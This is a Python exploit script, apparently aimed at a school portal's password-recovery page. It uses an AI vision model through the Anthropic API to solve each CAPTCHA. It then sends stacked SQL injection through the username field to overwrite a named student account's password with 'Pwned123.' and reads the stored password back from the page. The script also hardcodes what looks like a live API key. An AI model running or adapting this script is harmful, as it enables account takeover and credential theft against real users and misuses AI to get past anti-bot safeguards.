import requests
import time
import re
import base64
import anthropic
from anthropic.types import TextBlock
from bs4 import BeautifulSoup, Tag
from typing import Literal
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIGURACIÓN =================
ANTHROPIC_API_KEY = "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"
# URL DE TU STAGING (Local)
URL = "https://www.saes.cecyt9.ipn.mx/SendEmail/RecuperaPass.aspx"

# Usuario que vamos a usar para inyectar la consulta (debe existir)
INJECTOR_BOLETA = "2025090059"
# Usuario víctima al que le queremos cambiar la contraseña
TARGET_BOLETA = "2025090388"
NEW_PASSWORD = "Pwned123."
# =================================================

client = anthropic.Anthropic(api_key=ANTHROPIC_API_KEY)
MediaType = Literal["image/jpeg", "image/png", "image/gif", "image/webp"]


def detect_media_type(data: bytes) -> MediaType:
    if data.startswith(b"\xff\xd8\xff"):
        return "image/jpeg"
    if data.startswith(b"\x89PNG\r\n\x1a\n"):
        return "image/png"
    if data.startswith(b"GIF87a") or data.startswith(b"GIF89a"):
        return "image/gif"
    if data.startswith(b"RIFF") and data[8:12] == b"WEBP":
        return "image/webp"
    return "image/jpeg"


def get_captcha_claude(session, soup):
    vcid_input = soup.find(
        "input",
        {"id": "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha"},
    )
    if not isinstance(vcid_input, Tag):
        return None, None
    vcid = vcid_input.get("value")
    if not vcid:
        return None, None

    img_url = f"https://www.saes.cecyt9.ipn.mx/BotDetectCaptcha.ashx?get=image&c=c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha&t={vcid}"
    img_res = session.get(img_url)
    media_type = detect_media_type(img_res.content)
    img_base64 = base64.b64encode(img_res.content).decode("utf-8")

    prompt = "Extract exactly the 3 or 4 alphanumeric characters from this CAPTCHA image. Return ONLY the characters, no extra text."
    try:
        response = client.messages.create(
            model="claude-sonnet-4-6",
            max_tokens=10,
            messages=[
                {
                    "role": "user",
                    "content": [
                        {
                            "type": "image",
                            "source": {
                                "type": "base64",
                                "media_type": media_type,
                                "data": img_base64,
                            },
                        },
                        {"type": "text", "text": prompt},
                    ],
                }
            ],
        )
        text_block = next(
            (block for block in response.content if isinstance(block, TextBlock)), None
        )
        if not text_block:
            return vcid, None
        captcha_text = re.sub(r"[^a-zA-Z0-9]", "", text_block.text.strip())
        return (vcid, captcha_text) if len(captcha_text) >= 3 else (vcid, None)
    except Exception:
        return vcid, None


def execute_payload(session, payload):
    while True:
        try:
            res = session.get(URL, verify=False, timeout=10)
            soup = BeautifulSoup(res.text, "html.parser")
            vs_input = soup.find("input", {"id": "__VIEWSTATE"})
            ev_input = soup.find("input", {"id": "__EVENTVALIDATION"})
            if not isinstance(vs_input, Tag) or not isinstance(ev_input, Tag):
                continue

            vcid, captcha_text = get_captcha_claude(session, soup)
            if not captcha_text:
                continue

            data = {
                "__EVENTTARGET": "",
                "__EVENTARGUMENT": "",
                "__VIEWSTATE": vs_input.get("value"),
                "__VIEWSTATEGENERATOR": "B6DB4BEE",
                "__EVENTVALIDATION": ev_input.get("value"),
                "ctl00$mainCopy$Txt_usuario": payload,
                "ctl00$mainCopy$CaptchaCodeTextBox_Recupera": captcha_text,
                "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": vcid,
                "LBD_BackWorkaround_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": "0",
                "ctl00$mainCopy$sndmail": "Enviar Correo",
            }

            res = session.post(URL, data=data, verify=False, timeout=15)
            if "Captcha incorrecto" in res.text:
                continue

            return res.text
        except requests.exceptions.RequestException:
            time.sleep(2)
            continue


def verify_attack():
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})

    print("\n" + "=" * 50)
    print(" INICIANDO PRUEBA DE CONCEPTO CON VERIFICACIÓN EN TIEMPO REAL")
    print("=" * 50)

    # --- PASO 1: UPDATE ---
    print(
        f"\n[*] Paso 1: Inyectando UPDATE para cambiar contraseña de {TARGET_BOLETA}..."
    )
    payload_update = (
        f"{INJECTOR_BOLETA}'; "
        f"UPDATE Usuarios SET Password = '{NEW_PASSWORD}' WHERE Usuario = '{TARGET_BOLETA}'; "
        f"SELECT TOP 1 'a' AS E_MAIL_PERSONAL, 'a' AS NOMBRE FROM Usuarios;--"
    )

    res_update = execute_payload(session, payload_update)

    # Verificamos qué dijo el servidor (aunque sabemos que miente)
    if "Correo enviado correctamente" in res_update:
        print(
            "[+] Servidor respondió: 'Correo enviado correctamente'. (Puede ser un falso positivo)."
        )
    else:
        print("[-] Servidor respondió con error o algo inesperado.")

    time.sleep(2)

    # --- PASO 2: VERIFICACIÓN ---
    print(
        f"\n[*] Paso 2: Leyendo la contraseña de {TARGET_BOLETA} para verificar el UPDATE..."
    )
    # Usamos SELECT para extraer la contraseña actual
    payload_verify = (
        f"{INJECTOR_BOLETA}'; "
        f"SELECT TOP 1 Password AS E_MAIL_PERSONAL, 'a' AS NOMBRE FROM Usuarios WHERE Usuario = '{TARGET_BOLETA}';--"
    )

    res_verify = execute_payload(session, payload_verify)

    # Extraemos el valor que el servidor imprimió en el HTML
    match = re.search(
        r"Correo enviado correctamente a:\s*(.*?)</font>", res_verify, re.IGNORECASE
    )

    if match:
        current_password = match.group(1).strip()
        print(f"\n[+] RESULTADO DE LA VERIFICACIÓN:")
        print(f"    -> El sistema dice que la contraseña es: {current_password}")

        if current_password == NEW_PASSWORD:
            print("\n[🔥] ¡ÉXITO REAL! La contraseña cambió en la base de datos.")
            print("     El sistema no estaba mintiendo, el UPDATE funcionó.")
        else:
            print("\n[❌] FALSO POSITIVO CONFIRMADO.")
            print(
                f"     El sistema dijo que el UPDATE funcionó, pero la contraseña sigue siendo '{current_password}'."
            )
            print(
                "     Esto confirma que la base de datos tiene permisos de SOLO LECTURA (Read-Only)."
            )
    else:
        print(
            "[-] No se pudo extraer la contraseña. El WAF bloqueó el SELECT o la boleta no existe."
        )


if __name__ == "__main__":
    verify_attack()
